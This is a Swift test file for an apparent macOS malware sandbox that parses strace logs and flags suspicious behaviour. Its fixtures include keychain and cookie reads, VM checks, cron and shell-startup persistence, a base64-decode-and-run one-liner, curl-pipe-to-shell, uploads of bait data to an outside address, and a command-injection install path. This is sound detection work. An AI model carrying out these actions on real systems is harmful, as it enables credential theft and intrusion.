        #expect(!paths.contains { $0.hasSuffix("._preinstall") })
        #expect(plan.files.first { $0.path.hasSuffix("Tool.pkg/preinstall") }?.mode == 0o755)
        // The payload as empty files where it would be installed; nothing outside it, no AppleDouble files.
        #expect(plan.payload == ["Applications/Tool.app/Contents/MacOS/Tool"])
    }

    @Test func scriptsThatAreProgramsCantRun() throws {
        let tmp = try TempDir()
        let root = try expanded(tmp)
        try Data([0xCF, 0xFA, 0xED, 0xFE, 7, 0, 0, 1]).write(to: root.appendingPathComponent("Tool.pkg/Scripts/postinstall"))
        let plan = ChamberPackage.plan(expanded: root, packageName: "Setup.pkg") { _ in [] }
        #expect(plan.scripts.count == 2)
        #expect(plan.skipped == ["Tool.pkg/postinstall: A Mac program (Mach-O)"])
    }

    @Test func oddNamesAndPlacesAreMadeSafe() throws {
        let tmp = try TempDir()
        let root = try expanded(tmp)
        try Data(#"<pkg-info install-location="/tmp/x'; reboot; '"/>"#.utf8).write(to: root.appendingPathComponent("Tool.pkg/PackageInfo"))
        let plan = ChamberPackage.plan(expanded: root, packageName: "it's mine.pkg") { _ in [] }
        #expect(!plan.runner.contains("reboot"))
        #expect(plan.runner.contains("Downloads/it_s_mine.pkg"))
    }

    @Test func theImageRunsThePlan() throws {
        let tmp = try TempDir()
        let rootfs = tmp.url.appendingPathComponent("rootfs")
        _ = try tmp.file("rootfs/bin/busybox", "busybox")
        let pkg = try tmp.file("Setup.pkg", "xar!fake")
        let plan = ChamberPackage.plan(expanded: try expanded(tmp), packageName: "Setup.pkg") { _ in ["./Tool.app/Contents/MacOS/Tool"] }
        let data = try ChamberImage.build(rootfs: rootfs, sample: ChamberSample(pinning: pkg), seconds: 30, package: plan)
        let e = Dictionary(try CPIOReader.entries(data).map { ($0.name, $0) }, uniquingKeysWith: { _, b in b })
        let initScript = String(decoding: try #require(e["init"]).data, as: UTF8.self)
        #expect(initScript.contains("/bin/sh \(ChamberPackage.runnerPath)"))
        // The agent mounts a fresh /tmp, so nothing the package needs may be under it.
        #expect(initScript.contains("tmpfs tmp /tmp"))
        #expect(!ChamberPackage.sandbox.hasPrefix("/tmp/"))
        #expect(e[String(ChamberPackage.runnerPath.dropFirst())] != nil)
        #expect(e["Applications/Tool.app/Contents/MacOS/Tool"]?.data.isEmpty == true)
        #expect(e["Users/chamber/Downloads/Setup.pkg"] != nil)
        #expect(((e["\(ChamberPackage.sandbox.dropFirst())/Scripts/Tool.pkg/preinstall"]?.mode ?? 0) & 0o111) != 0)
        // The payload never replaces the chamber's own files.
        let sneaky = ChamberPackage.plan(expanded: try expanded(tmp), packageName: "Setup.pkg") { _ in ["./usr/bin/strace", "./init"] }
        let data2 = try ChamberImage.build(
            rootfs: rootfs, sample: ChamberSample(pinning: pkg), seconds: 30,
            package: ChamberPackagePlan(
                packageName: sneaky.packageName, scripts: sneaky.scripts, skipped: [], files: sneaky.files,
                payload: ["bin/busybox", "init", "var/macx/records/trace"], runner: sneaky.runner))
        let e2 = Dictionary(try CPIOReader.entries(data2).map { ($0.name, $0) }, uniquingKeysWith: { _, b in b })
        #expect(e2["bin/busybox"]?.data == Data("busybox".utf8))
        #expect(e2["init"]?.data.isEmpty == false)
        #expect(e2["var/macx/records/trace"] == nil)
    }

    @Test func aRealProductArchiveIsExpandedAndPlanned() throws {
        let tmp = try TempDir()
        let fm = FileManager.default
        let scripts = tmp.url.appendingPathComponent("scripts")
        let root = tmp.url.appendingPathComponent("root/Demo.app/Contents/MacOS")
        try fm.createDirectory(at: scripts, withIntermediateDirectories: true)
        try fm.createDirectory(at: root, withIntermediateDirectories: true)
        try Data("#!/bin/sh\necho pre\n".utf8).write(to: scripts.appendingPathComponent("preinstall"))
        try Data("#!/bin/bash\necho post\n".utf8).write(to: scripts.appendingPathComponent("postinstall"))
        for f in ["preinstall", "postinstall"] {
            try fm.setAttributes([.posixPermissions: 0o755], ofItemAtPath: scripts.appendingPathComponent(f).path)
        }
        try Data("x".utf8).write(to: root.appendingPathComponent("Demo"))
        let component = tmp.url.appendingPathComponent("Demo-component.pkg")
        let product = tmp.url.appendingPathComponent("Demo.pkg")
        let made = try? ProcessRunner().run(
            "/usr/bin/pkgbuild",
            [
                "--quiet", "--root", tmp.url.appendingPathComponent("root").path, "--scripts", scripts.path, "--identifier",
                "dev.example.demo",
                "--version", "1", "--install-location", "/Applications", component.path,
            ])
        guard made != nil,
            (try? ProcessRunner().run("/usr/bin/productbuild", ["--quiet", "--package", component.path, product.path])) != nil
        else { return }  // no pkgbuild here: nothing to test
        let out = tmp.url.appendingPathComponent("x")
        try ChamberPackage.expand(product, into: out)
        let plan = ChamberPackage.plan(expanded: out, packageName: "Demo.pkg")
        #expect(plan.scripts.map(\.phase) == [.preinstall, .postinstall])
        #expect(plan.payload.contains("Applications/Demo.app/Contents/MacOS/Demo"))
        #expect(plan.runner.contains("/bin/bash ./postinstall"))
    }

    @Test func packagesAreRecognisedByTheirHeader() throws {
        let tmp = try TempDir()
        let pkg = try tmp.file("Setup.pkg", "xar!\u{0}\u{1c}rest")
        #expect(ChamberPackage.isPackage(pkg))
        #expect(ChamberSession.canRun(pkg))
        let fake = try tmp.file("notes.pkg", "just text")
        #expect(!ChamberPackage.isPackage(fake))
    }
}

@Suite("One chamber run for the command line and the app")
struct ChamberSessionTests {
    @Test func refusesUntilTheChamberIsSetUp() throws {
        let tmp = try TempDir()
        let script = tmp.url.appendingPathComponent("x.sh")
        try Data("#!/bin/sh\necho hi\n".utf8).write(to: script)
        #expect(throws: ChamberSession.Problem.notSetUp) {
            try ChamberSession.run(script, store: ChamberStore(root: tmp.url.appendingPathComponent("none")), feed: nil)
        }
        #expect(ChamberSession.Problem.notSetUp.description.contains("macx chamber setup"))
    }

    @Test func takesShellScriptsButNotProgramsOrCompiledAppleScript() throws {
        let tmp = try TempDir()
        let sh = tmp.url.appendingPathComponent("a.sh")
        try Data("#!/bin/bash\necho hi\n".utf8).write(to: sh)
        #expect(ChamberSession.canRun(sh))
        #expect(!ChamberSession.canRun(URL(fileURLWithPath: "/bin/ls")))
        let scpt = tmp.url.appendingPathComponent("a.scpt")
        try Data("FasdUAS 1.101.10".utf8).write(to: scpt)
        #expect(!ChamberSession.canRun(scpt))
        #expect(!ChamberSession.canRun(tmp.url.appendingPathComponent("missing.sh")))
    }
}

@Suite("Chamber stages for the status bar")
struct ChamberStageTests {
    @Test func everyStageSaysWhatsHappening() {
        let stages: [ChamberSession.Stage] = [
            .preparing, .building, .booting, .running(limit: 60), .judging, .fetching(count: 2), .rerunning(round: 2),
        ]
        #expect(Set(stages.map(\.label)).count == stages.count)
        #expect(ChamberSession.Stage.running(limit: 60).label.contains("60 s"))
    }
}

/// Runs a chamber stand-in on this Mac with dash (close to the guest's busybox sh), with its records and answers
/// folders moved into a temp folder. Only harmless arguments are used: the live watch reads every command line.
enum StandIn {
    struct Result {
        var out: String
        var status: Int32
    }

    static func run(_ name: String, _ args: [String], records root: URL, cwd: URL? = nil, stdin: String? = nil) throws -> Result {
        let fm = FileManager.default
        guard let text = ChamberImage.standIns[name] else { throw CocoaError(.fileNoSuchFile) }
        let script = text.replacingOccurrences(of: ChamberImage.recordsDir, with: root.appendingPathComponent("records").path)
            .replacingOccurrences(of: ChamberImage.answersDir, with: root.appendingPathComponent("answers").path)
        let bin = root.appendingPathComponent("bin")
        try fm.createDirectory(at: bin, withIntermediateDirectories: true)
        try fm.createDirectory(at: root.appendingPathComponent("records"), withIntermediateDirectories: true)
        let path = bin.appendingPathComponent(name)
        try Data(script.utf8).write(to: path)
        let p = Process()
        p.executableURL = URL(fileURLWithPath: fm.fileExists(atPath: "/bin/dash") ? "/bin/dash" : "/bin/sh")
        p.arguments = [path.path] + args
        p.currentDirectoryURL = cwd ?? root
        let out = Pipe()
        p.standardOutput = out
        p.standardError = FileHandle.nullDevice
        let input = Pipe()
        p.standardInput = input
        try p.run()
        if let stdin { input.fileHandleForWriting.write(Data(stdin.utf8)) }
        try input.fileHandleForWriting.close()
        let data = out.fileHandleForReading.readDataToEndOfFile()
        p.waitUntilExit()
        return Result(out: String(decoding: data, as: UTF8.self), status: p.terminationStatus)
    }
}

@Suite("Detonation chamber: what the first Atomic Red Team run missed")
struct ChamberARTMissTests {
    let judge = ChamberJudge(guestHome: URL(fileURLWithPath: ChamberImage.guestHome))

    /// strace lines as the agent writes them (`-y` names each folder handle), from the sample (pid 365) on.
    func rules(_ lines: [String]) -> [String] {
        let head = #"365 1795494743.000000 execve("/bin/sh", ["/bin/sh", "./sample.sh"], 0x1 /* 1 var */) = 0"#
        let parsed = StraceLog.parse(([head] + lines).joined(separator: "\n"))
        return judge.judge(events: parsed.events, samplePID: 365).alerts.map(\.rule)
    }

    @Test func theAgentNamesFolderHandles() {
        #expect(ChamberImage.initScript(command: "/bin/sh ./x", seconds: 30).contains("strace -f -y "))
    }

    @Test func pathsRelativeToAFolderHandleAreResolved() {
        // ditto's tar walks ~/Library/Keychains with openat(dirfd, name).
        let lines = [
            #"365 1795494743.100000 openat(4</Users/chamber/Library/Keychains>, "login.keychain-db", O_RDONLY|O_LARGEFILE) = 5</Users/chamber/Library/Keychains/login.keychain-db>"#,
            #"365 1795494743.200000 openat(AT_FDCWD</Users/chamber/Library>, "Cookies/Cookies.binarycookies", O_RDONLY) = 6</Users/chamber/Library/Cookies/Cookies.binarycookies>"#,
        ]
        let parsed = StraceLog.parse(lines.joined(separator: "\n"))
        #expect(
            parsed.events.compactMap(\.filePath) == [
                "/Users/chamber/Library/Keychains/login.keychain-db", "/Users/chamber/Library/Cookies/Cookies.binarycookies",
            ])
        #expect(StraceLog.parse(#"365 1.5 openat(AT_FDCWD</a/b>, "../c/./d", O_RDONLY) = 3</a/c/d>"#).events.first?.filePath == "/a/c/d")
        #expect(Set(rules(lines)).isSuperset(of: ["reads-keychain", "reads-browser-data"]))
    }

    @Test func subshellsWithoutAProgramStayInTheTree() {
        // `if (ioreg -l | grep … | grep -iE 'VirtualBox|…')`: the subshell (366) only forks.
        let lines = [
            #"365 1795494743.100000 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
            #"366 1795494743.110000 clone(child_stack=NULL, flags=SIGCHLD) = 367"#,
            #"366 1795494743.110000 clone(child_stack=NULL, flags=SIGCHLD) = 368"#,
            #"367 1795494743.120000 execve("/usr/sbin/ioreg", ["ioreg", "-l"], 0x1 /* 1 var */) = 0"#,
            #"368 1795494743.120000 execve("/bin/grep", ["grep", "-iE", "Oracle|VirtualBox|VMWare|Parallels"], 0x1 /* 1 var */) = 0"#,
        ]
        #expect(rules(lines).contains("vm-check"))
    }

    @Test func aModelQueryFilteredForNotAMacIsAVMCheck() {
        let lines = [
            #"365 1795494743.100000 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
            #"366 1795494743.110000 clone(child_stack=NULL, flags=SIGCHLD) = 367"#,
            #"366 1795494743.110000 clone(child_stack=NULL, flags=SIGCHLD) = 368"#,
            #"367 1795494743.120000 execve("/usr/sbin/sysctl", ["sysctl", "-n", "hw.model"], 0x1 /* 1 var */) = 0"#,
            #"368 1795494743.120000 execve("/bin/grep", ["grep", "-v", "Mac"], 0x1 /* 1 var */) = 0"#,
        ]
        #expect(rules(lines).contains("vm-check"))
        // Looking for a Mac model without -v is ordinary.
        let plain = lines.dropLast() + [#"368 1795494743.120000 execve("/bin/grep", ["grep", "MacBook"], 0x1 /* 1 var */) = 0"#]
        #expect(!rules(Array(plain)).contains("vm-check"))
    }

    @Test func shellStartupFilesAndCronJobsArePersistence() {
        #expect(
            rules([
                #"365 1795494743.1 openat(AT_FDCWD</Users/chamber/Downloads>, "/Users/chamber/.bash_profile", O_WRONLY|O_CREAT|O_APPEND, 0666) = 3"#
            ]).contains("changes-shell-startup"))
        #expect(
            rules([#"365 1795494743.1 openat(AT_FDCWD</>, "/etc/zshrc", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 3"#]).contains(
                "changes-shell-startup"))
        #expect(
            rules([#"365 1795494743.1 openat(AT_FDCWD</>, "/usr/lib/cron/tabs/chamber", O_WRONLY|O_CREAT|O_TRUNC, 0600) = 3"#]).contains(
                "new-cron-job"))
        // Reading them is fine.
        #expect(rules([#"365 1795494743.1 openat(AT_FDCWD</>, "/Users/chamber/.zshrc", O_RDONLY) = 3"#]).isEmpty)
        // Developer-tool installers (nvm, rustup) add a line to ~/.zshrc and download with curl | sh: together that's
        // "Be careful", not "DON'T OPEN THIS".
        let installer = judge.judge(
            events: StraceLog.parse(
                [
                    #"365 1795494743.0 execve("/bin/sh", ["/bin/sh", "./install.sh"], 0x1 /* 1 var */) = 0"#,
                    #"365 1795494743.1 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
                    #"365 1795494743.1 clone(child_stack=NULL, flags=SIGCHLD) = 367"#,
                    #"366 1795494743.2 execve("/usr/bin/curl", ["curl", "-fsSL", "https://example.invalid/tool.sh"], 0x1 /* 1 var */) = 0"#,
                    #"367 1795494743.2 execve("/bin/sh", ["sh"], 0x1 /* 1 var */) = 0"#,
                    #"365 1795494743.3 openat(AT_FDCWD</>, "/Users/chamber/.zshrc", O_WRONLY|O_CREAT|O_APPEND, 0666) = 3"#,
                ].joined(separator: "\n")
            ).events, samplePID: 365)
        #expect(Set(installer.alerts.map(\.rule)).isSuperset(of: ["downloads-next-stage", "changes-shell-startup"]))
        #expect(installer.verdict == .caution)
    }

    @Test func crontabAndSqliteStandInsDoTheirJob() throws {
        let tmp = try TempDir()
        let cron = try #require(ChamberImage.standIns["crontab"])
        #expect(cron.contains("/usr/lib/cron/tabs"))
        let sqlite = try #require(ChamberImage.standIns["sqlite3"])
        #expect(sqlite.contains("file:"))  // sqlite3 "file:…Login Data?immutable=1" reads the file
        let db = try tmp.file("Login Data", "data")
        let r = try StandIn.run("sqlite3", ["file:\(db.path)?immutable=1", "SELECT origin_url FROM logins;"], records: tmp.url)
        #expect(r.out.contains(ChamberImage.baitMarker))
    }

    @Test func decodingIntoAFileAndRunningItIsCaught() {
        // T1027: `cat encoded | base64 -d > /tmp/art.sh; chmod +x /tmp/art.sh; /tmp/art.sh` (no #! line: ENOEXEC, and
        // the shell runs it itself).
        let lines = [
            #"365 1795494743.100000 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
            #"366 1795494743.110000 openat(AT_FDCWD</Users/chamber/Downloads>, "/tmp/art.sh", O_WRONLY|O_CREAT|O_TRUNC|O_LARGEFILE, 0666) = 3</tmp/art.sh>"#,
            #"366 1795494743.120000 execve("/bin/base64", ["base64", "-d"], 0x1 /* 1 var */) = 0"#,
            #"365 1795494743.300000 clone(child_stack=NULL, flags=SIGCHLD) = 367"#,
            #"367 1795494743.310000 execve("/tmp/art.sh", ["/tmp/art.sh"], 0x1 /* 1 var */) = -1 ENOEXEC (Exec format error)"#,
        ]
        let r = rules(lines)
        #expect(r.contains("base64-to-shell"))
        #expect(r.contains("exec-from-hidden-or-temp"))
        // Handing a temp script to an interpreter is ordinary (T1059.004 #1 stays quiet).
        #expect(
            !rules([
                #"365 1795494743.1 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
                #"366 1795494743.2 execve("/bin/sh", ["sh", "/tmp/art.sh"], 0x1 /* 1 var */) = 0"#,
            ]).contains("exec-from-hidden-or-temp"))
        // Installer's own sandbox isn't suspicious.
        #expect(
            !rules([#"365 1795494743.1 execve("/private/tmp/PKInstallSandbox.macx/Scripts/x/helper", ["./helper"], 0x1 /* 1 var */) = 0"#])
                .contains("exec-from-hidden-or-temp"))
    }

    @Test func aRelativeProgramIsResolvedFromTheWorkingFolder() {
        let lines = [
            #"365 1795494743.100000 openat(AT_FDCWD</tmp>, "x", O_RDONLY) = -1 ENOENT (No such file or directory)"#,
            #"365 1795494743.200000 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
            #"366 1795494743.300000 execve("./helper", ["./helper"], 0x1 /* 1 var */) = 0"#,
        ]
        let parsed = StraceLog.parse(lines.joined(separator: "\n"))
        #expect(parsed.events.first { $0.kind == "exec" }?.target?.path == "/tmp/helper")
    }
}

@Suite("Detonation chamber: review fixes")
struct ChamberReviewFixTests {
    let judge = ChamberJudge(guestHome: URL(fileURLWithPath: ChamberImage.guestHome))

    func events(_ lines: [String]) -> [ESEvent] {
        let head = #"365 1795494743.000000 execve("/bin/sh", ["/bin/sh", "./sample.sh"], 0x1 /* 1 var */) = 0"#
        return StraceLog.parse(([head] + lines).joined(separator: "\n")).events
    }

    func rules(_ lines: [String], _ requests: [ChamberRequest] = []) -> [String] {
        judge.judge(events: events(lines), samplePID: 365, requests: requests).alerts.map(\.rule)
    }

    @Test func guestTextCantDriveTheTerminal() {
        // A record whose URL or file names carry control characters (ESC sequences, OSC 52) isn't believed.
        let esc = "\u{1b}"
        let r = ChamberRequest.parse(
            "curl\tGET\thttp://a.example/\(esc)[2K\t\t\ncurl\tPOST\thttps://b.example/\t\t\t/tmp/a\(esc)]52;c;x\t/tmp/ok\n")
        #expect(r.map(\.url) == ["https://b.example/"])
        #expect(r.first?.uploads == ["/tmp/ok"])
        #expect(ChamberText.printable("ok\(esc)[3A\u{7}\u{9b}x\ttab") == "ok?[3A??x\ttab")
    }

    @Test func theAgentCantBeShadowedByThePayload() {
        let s = ChamberImage.initScript(command: "/bin/sh ./x", seconds: 30)
        for tool in [
            "/usr/bin/strace -f", "/usr/bin/timeout -s KILL", "/bin/cat ", "/usr/bin/head ", "/sbin/poweroff -f", "/bin/mount -t proc",
        ] {
            #expect(s.contains(tool), "\(tool)")
        }
        // /usr/local/bin, where packages put their tools, comes last, after the stand-ins.
        #expect(s.contains("PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin"))
    }

    @Test func theSampleCantForgeTheEvidenceSections() {
        // Everything else is killed before the agent prints, and the last section is the real one.
        #expect(ChamberImage.initScript(command: "/bin/sh ./x", seconds: 30).contains("/bin/kill -9 -1"))
        let console = [
            "==MACX-READY==", "==MACX-TRACE==", "1 1.0 fake", "==MACX-END==", "==MACX-SLEEPS==", "==MACX-SLEEPS-END==",
            "==MACX-TRACE==", "2 2.0 real", "==MACX-END==", "==MACX-REQUESTS==", "curl\tGET\thttps://x/\t\t", "==MACX-REQUESTS-END==",
            "==MACX-SLEEPS==", "600", "==MACX-SLEEPS-END==", "==MACX-OUTPUT==", "hi", "==MACX-OUTPUT-END==",
        ].joined(separator: "\n")
        let c = ChamberConsole.parse(console)
        #expect(c.trace == "2 2.0 real")
        #expect(c.sleeps == "600")
    }

    @Test func versionChecksAreNotAPipe() {
        let curl = (366, "/usr/bin/curl", ["curl", "-fsSL", "-o", "x.tgz", "https://example.invalid/x.tgz"])
        for argv in [["python3", "--version"], ["node", "-v"], ["perl", "-v"], ["bash", "--version"], ["python3", "-V"]] {
            let lines = [
                #"365 1795494743.1 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
                #"366 1795494743.2 execve("\#(curl.1)", [\#(curl.2.map { "\"\($0)\"" }.joined(separator: ", "))], 0x1 /* 1 var */) = 0"#,
                #"365 1795494743.3 clone(child_stack=NULL, flags=SIGCHLD) = 367"#,
                #"367 1795494743.4 execve("/usr/bin/\#(argv[0])", [\#(argv.map { "\"\($0)\"" }.joined(separator: ", "))], 0x1 /* 1 var */) = 0"#,
            ]
            #expect(!rules(lines).contains("downloads-next-stage"), "\(argv)")
        }
        #expect(NextStage.code(["sh"]) == .stdin)
        #expect(NextStage.code(["bash", "-x"]) == .stdin)
        #expect(NextStage.code(["python3", "-"]) == .stdin)
        #expect(NextStage.code(["python3", "--version"]) == .none)
    }

    @Test func cdIsFollowed() {
        #expect(StraceLog.traceSyscalls.contains("chdir"))
        #expect(StraceLog.traceSyscalls.contains("fchdir"))
        let e = events([
            #"365 1795494743.1 openat(AT_FDCWD</Users/chamber/Downloads>, "a", O_RDONLY) = 3</Users/chamber/Downloads/a>"#,
            #"365 1795494743.2 chdir("/tmp")   = 0"#,  // strace pads short calls to line up the result
            #"365 1795494743.3 clone(child_stack=NULL, flags=SIGCHLD) = 366"#,
            #"366 1795494743.4 execve("./p", ["./p"], 0x1 /* 1 var */) = 0"#,
            #"365 1795494743.5 fchdir(4</Users/chamber/Library>)  = 0"#,
            #"365 1795494743.6 openat(AT_FDCWD, "Keychains/login.keychain-db", O_RDONLY) = -1 EACCES (Permission denied)"#,
        ])
        #expect(e.first { $0.kind == "exec" && $0.target?.pid == 366 }?.target?.path == "/tmp/p")
        let saved = [ChamberRequest(tool: "curl", method: "GET", url: "https://x/p", output: "/tmp/p")]
        #expect(judge.judge(events: e, samplePID: 365, requests: saved).alerts.contains { $0.rule == "downloads-next-stage" })
    }

    @Test func aLinkToBaitIsReadAsTheBait() {
        // -y names the file the handle really points at.
        let r = rules([
            #"365 1795494743.1 openat(AT_FDCWD</tmp>, "/tmp/x", O_RDONLY|O_LARGEFILE) = 3</Users/chamber/Library/Keychains/login.keychain-db>"#
        ])
        #expect(r.contains("reads-keychain"))
    }

    @Test func oddNamesDontConfuseTheResult() {
        // A folder named like a failed call, inside a -y annotation (strace escapes < and > there, not parentheses).
        let p = StraceLog.parse(#"365 1.5 openat(5</tmp/x) = -1 E>, "login.keychain-db", O_RDONLY) = 3</tmp/x) = -1 E/login.keychain-db>"#)
        #expect(p.events.first?.filePath == "/tmp/x) = -1 E/login.keychain-db")
        #expect(p.skipped == 0)
    }

    @Test func onlyInstallersScriptsFolderIsExempt() {
        let scripts = rules([
            #"365 1795494743.1 execve("/private/tmp/PKInstallSandbox.macx/Scripts/x/helper", ["./helper"], 0x1 /* 1 var */) = 0"#
        ])
        #expect(!scripts.contains("exec-from-hidden-or-temp"))
        let dropped = rules([#"365 1795494743.1 execve("/private/tmp/PKInstallSandbox.macx/payload", ["./payload"], 0x1 /* 1 var */) = 0"#])
        #expect(dropped.contains("exec-from-hidden-or-temp"))
    }

    @Test func aFloodOfRequestsCantHideTheUpload() {
        var lines = (0..<900).map { "curl\tGET\thttps://junk.example/\($0 % 3)\t\t" }
        lines.append("curl\tPOST\thttps://203.0.113.9/up\t\tbait\t/tmp/out.zip")
        let r = ChamberRequest.parse(lines.joined(separator: "\n"))
        #expect(r.contains { $0.carries == ["bait"] })
        #expect(r.count == 4)  // repeats are one request
        // Over the cap, the plain ones give way.
        let many = (0..<600).map { "curl\tGET\thttps://junk.example/\($0)\t\t" } + ["curl\tPOST\thttps://203.0.113.9/up\t\t\t/tmp/k"]
        let capped = ChamberRequest.parse(many.joined(separator: "\n"))
        #expect(capped.count == ChamberRequest.maxLines)
        #expect(capped.last?.uploads == ["/tmp/k"])
        #expect(ChamberImage.initScript(command: "/bin/sh ./x", seconds: 30).contains("/usr/bin/awk"))
    }

    @Test func standInFixes() throws {
        let tmp = try TempDir()
        let work = tmp.url.appendingPathComponent("work")
        try FileManager.default.createDirectory(at: work, withIntermediateDirectories: true)
        // Inline data that carries a bait file's content is marked too.
        _ = try StandIn.run(
            "curl", ["-d", "k=\(ChamberImage.baitMarker)-secret", "https://example.invalid/a"], records: tmp.url, cwd: work)
        // Options with a value aren't web addresses.
        _ = try StandIn.run(
            "curl", ["--url-query", "q=1", "--doh-url", "https://doh.example/q", "--hsts", "h.txt", "https://example.invalid/b"],
            records: tmp.url, cwd: work)
        _ = try StandIn.run("wget", ["-Y", "on", "https://example.invalid"], records: tmp.url, cwd: work)
        let r = ChamberRequest.parse(try tmp.read("records/requests"))
        #expect(r.map(\.url) == ["https://example.invalid/a", "https://example.invalid/b", "https://example.invalid"])
        #expect(r.first?.carries == ["bait"])
        #expect(r.last?.output?.hasSuffix("/work/index.html") == true)
    }

    @Test func bigPackageFilesAreSkippedBeforeTheyAreRead() throws {
        let tmp = try TempDir()
        _ = try tmp.file("x/Scripts/postinstall", "#!/bin/sh\necho\n")
        _ = try tmp.file("x/Scripts/big.bin", String(repeating: "a", count: 2000))
        let plan = ChamberPackage.plan(expanded: tmp.url.appendingPathComponent("x"), packageName: "P.pkg", maxScriptBytes: 1000) { _ in []
        }
        #expect(plan.files.map { ($0.path as NSString).lastPathComponent } == ["postinstall"])
    }

    @Test func aVeryDeepChainOfForksStillCounts() {
        var lines: [String] = []
        var parent = 365
        for child in 366..<666 {
            lines.append("\(parent) 1795494743.1 clone(child_stack=NULL, flags=SIGCHLD) = \(child)")
            parent = child
        }
        lines.append(#"\#(parent) 1795494743.2 openat(AT_FDCWD</>, "/Users/chamber/Library/Keychains/login.keychain-db", O_RDONLY) = 3"#)
        #expect(rules(lines).contains("reads-keychain"))
    }
}
